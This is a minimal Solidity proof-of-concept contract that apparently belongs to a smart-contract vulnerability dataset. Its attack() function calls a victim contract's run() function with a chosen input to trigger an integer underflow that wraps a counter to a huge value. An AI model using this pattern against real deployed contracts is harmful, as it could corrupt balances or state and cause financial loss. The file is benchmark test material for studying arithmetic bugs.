pragma solidity ^0.4.24;

import "../dataset/arithmetic/integer_overflow_minimal.sol";

contract IntegerOverflowMinimalAttack {
    IntegerOverflowMinimal public victim;

    constructor(address _victim) public {
        victim = IntegerOverflowMinimal(_victim);
    }

    // Trigger an underflow: subtract more than current count (1),
    // causing count to wrap around to a huge value.
    function attack(uint256 input) public {
        victim.run(input);
    }
}
